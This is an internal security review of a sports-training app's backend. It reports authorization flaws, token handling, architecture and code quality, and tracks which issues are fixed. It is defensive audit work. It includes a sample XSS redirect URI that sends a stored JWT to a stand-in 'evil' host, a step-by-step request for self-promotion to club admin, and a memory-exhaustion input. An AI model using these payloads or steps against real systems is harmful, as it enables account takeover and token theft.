# Backend review — architecture, security, code quality

_Date: 2026-12-03 · Scope: `backend/` at `82a1ee2` (585 main classes, ~50k LOC, 72 test classes) · Disabled areas (`ai/` chat, Bluetooth) excluded except where they leak into active code._

Method: manual read of the security core (auth, OAuth server, JWT, config), then a controller-by-controller authorization trace of every active package (club, chat, media, notification, skills, training, coach, plan, race, goal, pacing, context, mcp, integration). Every Critical/High finding was confirmed by reading the service code; items marked ✔ were re-verified independently. Tests were **not** run (Testcontainers needs Docker).

---

## 1. Executive summary

The codebase is well organised for its size: feature-first packages, constructor injection everywhere (0 field `@Autowired`), record DTOs, central exception handling, bounded Caffeine caches, outbound HTTP timeouts, HMAC-verified Polar/Nolio webhooks, PKCE + atomic single-use auth codes, XXE-safe GPX parsing, no regex injection. Many earlier hardening passes are visible.

**The weak spot is object-level authorization.** The "checks live in services" rule is applied per-method by hand, and it is missing in a recurring pattern: *the caller is authorized against resource A (path id), but a second id (target membership, trainingId, session, athlete email, storage pointer) is trusted without checking it belongs to A or to the caller.* Two facts make this exploitable by any signed-up user:

1. **Anyone can become a COACH** (`POST /api/auth/role`, onboarding).
2. **Anyone can create a club and become its OWNER.**

So every "coach-only" or "club-admin-only" guard is effectively "authenticated-only" unless it also scopes the target.

Top 5 to fix first:

| # | Issue | Severity |
|---|---|---|
| C1 | Coach CSV import adds **any user by email** as your athlete → full read/write on their data | Critical ✔ |
| C2 | Club role change doesn't check the membership belongs to the club → self-promote to ADMIN of **any** club | Critical ✔ |
| C3 | Session upload trusts client `fitFileId`/`fitGcsObject` → read & delete other users' FIT files | Critical ✔ |
| C4 | OAuth dynamic registration accepts `javascript:` redirect URIs → XSS on the frontend origin → JWT theft | High ✔ |
| C5 | Login reconciles accounts by unverified email → account takeover | High ✔ |

---

## 2. Security findings

### Critical

**C1. Coach athlete import = takeover of any account by email** ✔
`coach/AthleteImportService.java:51-118` (`POST /api/coach/athletes/import`). Only checks the caller's role is COACH (self-assignable), then `findByEmail` → `groupService.addAthleteToGroup` with no invite/consent. Afterwards `CoachService.isCoachOfAthlete(attacker, victim)` is true → read all sessions/FIT/GPS/PMC/goals, edit/delete trainings, schedule workouts. The per-row error "No user with that email" is also an account-enumeration oracle.
*Fix:* import must create pending invitations the athlete accepts (reuse `CoachInviteService`), never direct group membership; return a uniform result per row.

**C2. Club member role change across clubs** ✔
`club/membership/ClubMembershipService.java:205-226`. Caller's role is checked in `clubId`, target is `findById(membershipId)` with no `target.getClubId().equals(clubId)` check (`removeMember` has it). Attack: own club A, request to join B (even PENDING), `PUT /api/clubs/A/members/{myMembershipInB}/role {"role":"ADMIN"}`. Also `ClubAuthorizationService.requireAdminOrOwner` doesn't require `status == ACTIVE`, so the PENDING admin can approve themselves or act immediately.
*Fix:* add the club match check; require ACTIVE in all role checks.

**C3. Client-controlled FIT storage pointers** ✔
`POST /api/sessions` binds the `CompletedSession` entity; `SessionService.guardForeignReferences` (l.437-448) checks only `id` and `scheduledWorkoutId`. `fitFileId`, `fitGcsObject`, `stravaActivityId` are persisted as sent. `FitFileStore.read/delete` (`training/history/fit/FitFileStore.java:125,139`) then act on those pointers → read any user's FIT (GPS tracks), delete it on session delete/re-upload. A spoofed `stravaActivityId` also blocks the real owner's import (dedupe is global).
*Fix:* bind a request record, never the entity; server-owned fields (`fit*`, `strava*`, `userId`, ids) must only be set by the server.

### High

**C4. OAuth consent → stored `javascript:` redirect → XSS** ✔
`oauth/OAuthController.register` stores any `redirect_uris`; `approveConsent` builds `redirectUri + "?code=…"` and the frontend does `window.location.href = redirectUrl` (`oauth-consent.component.ts:81`). With `redirect_uri=javascript:fetch('//evil/'+localStorage.token)//`, one click on "Connect" runs script on the app origin; the JWT is in `localStorage` and there is no CSP. Even with an `https` URI, DCR lets anyone mint a client named "Claude" that phishes a 30-day full-power token.
*Fix:* accept only `https://` (and `http://localhost`/loopback) redirect URIs at registration and re-validate at consent; show the redirect host on the consent screen; frontend should refuse non-http(s) URLs; add a CSP.

**C5. Account takeover through email reconciliation** ✔
`auth/AccountLinkingService.java:43-56, 90-104`: Strava/Google sign-in attaches to any existing user with the same email. Google's `email_verified` isn't read (`GoogleOAuthService.java:95-99`), and the Strava profile email is not a verified identity claim for this purpose. An attacker controlling a provider account that reports the victim's email signs in as the victim.
*Fix:* only auto-link on `email_verified == true` from Google; never auto-link from Strava/Polar/Suunto — require the user to be logged in and use the explicit `/link/*` flow.

**H1. Invite codes served from cache without authorization** ✔
`club/invite/ClubInviteCodeService.java:155`: `@Cacheable(key="#clubId")` wraps the method that calls `requireAdminOrCoach`. For 10 min after an admin views codes, any user gets them and can join the private club.
*Fix:* do the auth check outside the cached method (controller or a non-cached façade). Audit every `@Cacheable` for this pattern — the cache key must never stand in for an authorization decision.

**H2. Trainings readable/taggable via foreign `trainingId`** — the same missing check in several places:
- `club/session/SessionTrainingLinkService.java:48-84` (+ MCP `McpClubTools.linkTrainingToSession`): no access check on `trainingId`, no session-in-club check; `addClubIdToTraining` then grants the attacker's club read access to the victim's training via `clubIds`.
- `plan/TrainingPlanService` create/update: arbitrary `trainingIds` returned fully populated; `createPlan` skips `verifyAssignableAthletes` → activate pushes workouts + notifications into any user's calendar and linked devices.
- `coach/ScheduleService.scheduleWorkout:149`, `CoachService.assignTraining/selfAssignTraining` (+ MCP scheduling/assign tools), `WorkoutSyncPayloadResolver:61-79`, `ZwiftIntegrationController:74-82`, `ClubSessionService` (`linkedTrainingId` enrichment).
*Fix:* one choke point — e.g. `TrainingAccessService.requireReadable(userId, trainingId)` — called whenever a trainingId comes from a client; make `TrainingService.getTrainingById` without a caller id package-private.

**H3. Club tests overwrite any user's FTP/paces/weight**
`club/test/ClubTestResultService.java:88-94,140-167`: coach-supplied `athleteId` not checked for club membership; `applyReferences` writes the victim's thresholds.

**H4. Goal create honours client `id`** ✔
`goal/RaceGoalService.createGoal:46-53` never nulls `id` → `save` overwrites another user's goal. Same root cause as C3 (entity binding). `Race`, `TrainingPlan`, `ZoneSystem`, `Training` are also bound as entities — `Training` and `ZoneSystem` reset owner fields, but `TrainingService` accepts client `clubIds/groupIds` (publish into any club's library — Medium).

### Medium

- **Unauthenticated Suunto webhook** (`integration/suunto/SuuntoWebhookController.java:43-73`): no signature/secret; `workoutid` concatenated raw into the Suunto URL (`SuuntoApiClient:95`) → path manipulation using the victim's token; quota burn.
- **Strava webhook** trusts `owner_id` and doesn't verify the fetched activity's `athlete.id` matches (`StravaWebhookController:74-112`).
- **Cross-club reads**: GPX download (`SessionGpxService:63-74`) and Strava kudos (`StravaKudosService:37-48`) don't check the session/event belongs to the path club.
- **Removed members regain group chat** — `ClubGroup.memberIds` isn't cleaned on leave/remove; `syncAutoMembers` reactivates chat membership.
- **Tokens**: JWT lifetime is **30 days** (`jwt.expiration` default 2592000000; CLAUDE.md says 24h), no revocation/denylist, the `role` claim is stale until expiry (`/api/auth/role` doesn't reissue), the MCP OAuth token is the same full-scope app JWT (no audience/scope), and deleting an OAuth client doesn't revoke its tokens. Two separate JWT builders (`AuthController`, `OAuthService`) — centralise in one `JwtService`.
- **PKCE optional** in the OAuth server (OAuth 2.1/MCP require it); client-secret hash compared with `String.equals`.
- **Third-party OAuth tokens stored in plaintext** on `User` (Strava, Garmin, Polar, Suunto, Zwift, Nolio — 12 fields). Encrypt at rest (envelope encryption with a KMS key) and move to a separate `ProviderCredentials` collection.
- **No rate limiting** outside the (disabled) AI chat: `/oauth/register` (unbounded DB growth), race web-search / ai-complete (Anthropic spend), login callbacks.
- **Login OAuth flows (Strava/Google/Polar/Suunto) carry no `state`** → login/link CSRF. `OAuthStateSigner` already exists — reuse it.
- **Actuator**: `prometheus`, `metrics`, `startup` exposed to any authenticated user (and anyone can sign up). Restrict to an internal port or an admin principal.

### Low

- Unbounded / negative page size on club feed and gazette editions (500 on negative).
- Club test formula evaluator allows instance methods with no length limit (`'a'.repeat(2e9)` OOM) — no RCE (type refs blocked).
- Signed upload URL has no `x-goog-content-length-range`; `requestUploadUrl` accepts any `clubId` prefix.
- `GET /api/clubs/{id}` exposes private club details; DRAFT gazette editions readable by members.
- Club coaches get full `isCoachOfAthlete` rights over every club member, and can make it permanent via personal coach groups.
- `IllegalStateException` → 400 with raw message (can leak internal text, e.g. provider errors).
- Polar/Suunto link callbacks lack `state`; `toggleFavorite` mutates a shared document with read access only.

---

## 3. Architecture

**Strengths:** feature-first packaging is real, not nominal; MCP is a thin adapter over the same services as REST (good — one place to fix auth); broker abstraction for the club feed; native-image hints maintained; Mongo indexes declared and created at startup.

**Issues:**

1. **Authorization is not a layer.** It's ~a dozen access services plus ad-hoc checks inside business methods. Every finding above is a missed call. Recommend:
   - Resource-scoped loaders: `trainingAccess.loadReadable(caller, id)`, `clubAccess.loadMembership(caller, clubId, membershipId)` that *return* the entity only after checking — so code can't fetch by raw `repository.findById`.
   - An ArchUnit rule: controllers/MCP tools may not depend on repositories; services that accept a foreign id must go through the loaders.
   - A parameterised "IDOR test kit": for every endpoint, call as an unrelated user and as a club-owner-of-another-club and assert 403/404.
2. **Entities as API contracts.** `Training`, `RaceGoal`, `Race`, `TrainingPlan`, `ZoneSystem`, `CompletedSession` are bound from `@RequestBody` (plus 9 `Map<String,Object>` bodies). This is the root of C3/H4/M3. Introduce request records per command; map explicitly.
3. **`@Transactional` is a no-op.** 37 `@Transactional` annotations, but no `MongoTransactionManager` bean — Spring Boot only enables transaction management when a `TransactionManager` exists, so these are silently ignored. Multi-document writes (club join + chat sync, plan activation, coach assignments) aren't atomic. Either declare `MongoTransactionManager` (needs a replica set — Atlas is fine; Testcontainers Mongo must run as a replica set) or remove the annotations and design for idempotent, compensating writes. No `@Version` on any document either → lost updates on read-modify-write.
4. **Single-instance assumptions on Cloud Run** (`--allow-unauthenticated`, default autoscaling, CPU throttled outside requests):
   - `@Scheduled` jobs (daily 07:00 reminders, cleanups, spotlight expiry) run on every instance → duplicate pushes, and may not run at all when CPU is throttled/scaled to zero. Use Cloud Scheduler → authenticated endpoint, or ShedLock + `--no-cpu-throttling`/min-instances.
   - Chat SSE fan-out is local only (`ChatSseBroadcaster` comment: "broker support deferred") → messages lost across instances. Route through the existing feed broker abstraction.
   - Caffeine caches are per-instance; `@CacheEvict` on one instance leaves stale entries elsewhere (up to TTL).
   - Reminders fire at 07:00 **server time (UTC)**, not the athlete's local time.
5. **Package coupling / cycles.** `training → mcp` (`TrainingEffectivenessController` uses `McpAccessResolver`), `race → ai` (`RaceController` uses `ai.tools.race.RaceSummary`), `maintenance → ai`, `config → ai/mcp/club`, `auth → integration` (Polar/Suunto in `AuthController`). Cycles exist among `training ↔ club ↔ coach ↔ integration ↔ plan`. The disabled `ai/` package can't be removed cleanly because active code depends on it. Move shared DTOs/access resolvers into the owning domain; use events (already used for workout sync) for cross-domain reactions.
6. **`User` is a god document** (156 lines, ~69 fields): identity, profile, thresholds, settings, AI prompt, and six providers' credentials. Every `findById(user)` loads secrets; any accidental serialisation leaks them. Split credentials and integration state into their own collection.
7. Spring AI **2.0.0-M2 milestone** in production and a manual OAuth implementation alongside the unused `spring-boot-starter-oauth2-client`. `OAuthController.frontendBaseUrl()` derives the frontend URL by string-replacing `api.` / `:8080` — make it explicit config.

---

## 4. Code quality

**Good:** zero field injection, zero `System.out`/`printStackTrace`, consistent exception hierarchy with a non-leaking 500 handler, records widely used, explanatory Javadoc on security-sensitive code, timeouts on outbound HTTP, bounded caches, constant-time compares in webhooks.

**To improve:**
- **God classes:** `AuthController` (515 lines, 12 deps: login for 5 providers + settings + linking + onboarding + JWT minting), `SessionService` (481), `ClubSessionService` (459), `ClubGazetteService` (436). Split `AuthController` into `LoginController` (per provider), `AccountLinkController`, `UserSettingsController`, and a `JwtService`.
- **Duplication:** the provider login callbacks are near-identical (exchange → findOrCreate → JWT → map); a `LoginProvider` strategy would remove ~150 lines and give one place for `state` checks. JWT building duplicated in two classes.
- **48 `catch (Exception …)`** blocks — several swallow errors with a `warn` (e.g. FIT deletes); some return `e.getMessage()` to clients (`AthleteImportService:117`).
- **Untyped maps:** responses built as `HashMap<String,Object>` in `AuthController`; 9 `@RequestBody Map<String,…>` endpoints bypass validation.
- **Validation:** `@Valid` used sporadically; page sizes, formula lengths, list sizes not bounded consistently. A shared `PageRequests.of(page, size)` clamp would fix the page-size class of bugs.
- **Stale config:** `logging.level.com.example.trainingplannerbackend` (wrong package — no effect); CLAUDE.md says JWT lifetime is 24h but it's 30 days.
- **Tests:** 72 test classes for 585 classes. `club/` (10.9k LOC, the largest package and where most authz bugs are) has 1 unit test plus a few flow ITs. There are no negative-authorization tests; the authz bugs above would each be caught by a one-line "other user gets 403" test.

---

## 5. Suggested remediation order

1. **This week:** C1–C5, H1 (each is a few lines; add an IDOR regression test per fix). Restrict OAuth redirect URIs + frontend scheme check; turn off email auto-linking.
2. **Next:** the trainingId choke point (H2), entity→request-record migration for the six bound entities, Suunto webhook auth, Strava owner check, cross-club checks.
3. **Then:** token model (short-lived access + refresh, revocation, MCP-scoped tokens, mandatory PKCE), encrypt provider tokens, rate limiting, actuator lockdown.
4. **Structural:** decide on Mongo transactions vs. idempotent design, move schedulers to Cloud Scheduler / ShedLock, broker-backed chat SSE, break `training→mcp` / `race→ai` dependencies, ArchUnit rules, split `AuthController` and `User`.

---

## 6. Remediation status (branch `ccr-d6bce933-6s26rr`)

| Finding | Status |
|---|---|
| C1 coach import by email | **Fixed** — import sends invite codes + in-app invitations; nobody is added without redeeming; uniform per-row result |
| C2 cross-club role change | **Fixed** — target must belong to the path club and be ACTIVE; all admin/coach checks require ACTIVE |
| C3 client FIT/provider pointers | **Fixed** — server-owned session fields reset on create, kept on own update |
| C4 `javascript:` redirect / OAuth | **Fixed** — `RedirectUriPolicy` at registration and consent, frontend guard, redirect host shown, mandatory PKCE, per-IP registration limit |
| C5 email takeover | **Fixed** — reconciliation only on provider-verified email on both sides; Strava never reconciles |
| H1 cached invite codes | **Fixed** — auth before cache |
| H2 foreign `trainingId` | **Fixed** — plans, scheduling, assignment, MCP tools, workout sync, Zwift, club session links (`TrainingAccessService.loadReadable/loadWritable`) |
| H3 club test thresholds | **Fixed** — athlete must be an ACTIVE member |
| H4 client ids on create | **Fixed** — goal, race, plan, training (incl. Nolio sync state) |
| Training `clubIds/groupIds` | **Fixed** — must be the caller's clubs/groups |
| Suunto webhook | **Fixed** — strict `workoutid`, encoded URLs, HMAC check (`SUUNTO_WEBHOOK_SECRET`; header name assumed `X-HMAC-SHA256-Signature`, verify with Suunto docs before setting the secret) |
| Strava webhook owner | **Fixed** — activity athlete must match; dedupe per user. Rows written earlier with a forged `stravaActivityId` still need a one-off cleanup (global unique index) |
| Cross-club GPX / kudos, chat after removal, SSE on removal | **Fixed** (SSE close is per instance) |
| Tokens | **Fixed** — central `JwtService`, revocation (`tokenVersion`, `POST /api/auth/logout-all`), role from DB, MCP tokens scoped to `/mcp` and revoked with their client. Lifetime unchanged (30 days, no refresh tokens) |
| Provider tokens at rest | **Fixed, opt-in** — AES-GCM when `TOKEN_ENCRYPTION_KEY` is set |
| Rate limiting | **Fixed** — `/oauth/register`, race web-search / ai-complete |
| Login/link CSRF (`state`) | **Fixed** — Strava/Google (browser nonce), Polar/Suunto link (signed state) |
| Actuator, library error text, page sizes, formula DoS, private club details, drafts, favorite | **Fixed** |
| Signed upload size limit | **Not done** — would break current clients (needs header + bucket CORS); size enforced at confirm + cleanup |
| `@Transactional` no-op | **Opt-in** — `MONGO_TRANSACTIONS_ENABLED=true` (needs a replica set) |
| Duplicate scheduled jobs | **Fixed for daily reminders** (`ScheduledJobLock`); other jobs are idempotent. CPU throttling on Cloud Run can still skip runs — consider Cloud Scheduler or `--no-cpu-throttling` |
| Chat SSE across instances, per-instance caches | **Open** — needs broker routing for chat |
| Layering | **Fixed** — `training→mcp`, `race→ai` removed (`AthleteAccessService`, `race.RaceSummary`); `AuthController` split |
| `User` god document, `@Version` optimistic locking, CSP header | **Open** |
